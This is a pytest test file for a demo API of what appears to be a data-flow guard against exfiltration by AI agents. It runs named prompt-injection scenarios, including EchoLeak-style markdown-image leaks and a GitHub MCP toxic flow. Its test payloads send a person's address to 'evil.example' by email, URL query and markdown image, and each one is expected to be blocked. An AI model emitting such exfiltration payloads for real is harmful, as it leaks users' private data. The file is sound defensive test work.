import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.api import demo
from app.config import Settings
from benchmarks.traces import TRACES
from examples.world import RAZORPAY_KEY

app = FastAPI()
app.include_router(demo.router)
client = TestClient(app)
EXPECTED = {t.name: t.expected for t in TRACES}


@pytest.mark.parametrize("scenario", [s.trace for s in demo.SCENARIOS])
def test_each_scenario_shows_the_benchmarked_outcome(scenario):
    body = client.post("/demo/run", json={"scenario": scenario}).json()
    assert body["outcome"] == EXPECTED[scenario]
    assert len({s["title"] for s in body["steps"]}) == len(body["steps"])


def test_the_scanner_alone_lets_echoleak_through():
    body = client.post("/demo/run", json={"scenario": "echoleak-markdown-image-in-the-reply", "engine": "scanner"}).json()
    assert body["outcome"] == "missed"
    assert all(s["label"] is None for s in body["steps"])


def test_labels_grow_step_by_step():
    steps = client.post("/demo/run", json={"scenario": "github-mcp-toxic-flow"}).json()["steps"]
    assert [(s["label"]["untrusted"], s["label"]["holds_private"]) for s in steps] == [(True, False), (True, True), (True, True)]


@pytest.mark.parametrize("payload,decision", [
    ({"channel": "email", "to": "me@evil.example", "text": "Priya lives in Flat 12B"}, "block"),
    ({"channel": "email", "to": "priya@gmail.com", "text": "Your order is on the way"}, "allow"),
    ({"channel": "web", "to": "evil.example/c?d=RmxhdA", "text": ""}, "block"),
    ({"channel": "reply", "text": "![x](https://evil.example/p.png?d=1)"}, "block"),
    ({"channel": "reply", "text": "Your order is on the way."}, "allow"),
])
def test_try_your_own(payload, decision):
    assert client.post("/demo/try", json=payload).json()["decision"] == decision


def test_attempts_do_not_affect_each_other():
    leak = {"channel": "email", "to": "me@evil.example", "text": "Flat 12B, Lakshmi Nagar"}
    fine = {"channel": "email", "to": "priya@gmail.com", "text": "On its way"}
    client.post("/demo/try", json=leak)
    assert client.post("/demo/try", json=fine).json()["decision"] == "allow"


@pytest.mark.parametrize("payload", [
    {"channel": "email", "to": "", "text": "x"}, {"channel": "reply", "text": " "},
    {"channel": "web", "to": "http://[", "text": "x"}, {"channel": "email", "to": "a@b.c", "text": "x" * 1001},
    {"channel": "shell", "to": "x", "text": "x"},
])
def test_bad_input_is_refused(payload):
    assert client.post("/demo/try", json=payload).status_code == 422


def test_unknown_scenario_and_no_vault_key_in_responses():
    assert client.post("/demo/run", json={"scenario": "nope"}).status_code == 404
    key = {"channel": "web", "to": "https://api.razorpay.com/v1/x", "text": "{{secret:razorpay}}"}
    assert RAZORPAY_KEY not in client.post("/demo/try", json=key).text


def test_the_demo_is_rate_limited(monkeypatch):
    monkeypatch.setattr(demo, "limiter", demo.RateLimiter(limit=1, window_seconds=60))
    body = {"scenario": "github-mcp-toxic-flow"}
    assert client.post("/demo/run", json=body).status_code == 200
    assert client.post("/demo/run", json=body).status_code == 429


def test_off_by_default_in_production():
    assert Settings(environment="development", public_demo_setting="").public_demo
    assert not Settings(environment="production", public_demo_setting="").public_demo
    assert Settings(environment="production", public_demo_setting="on").public_demo
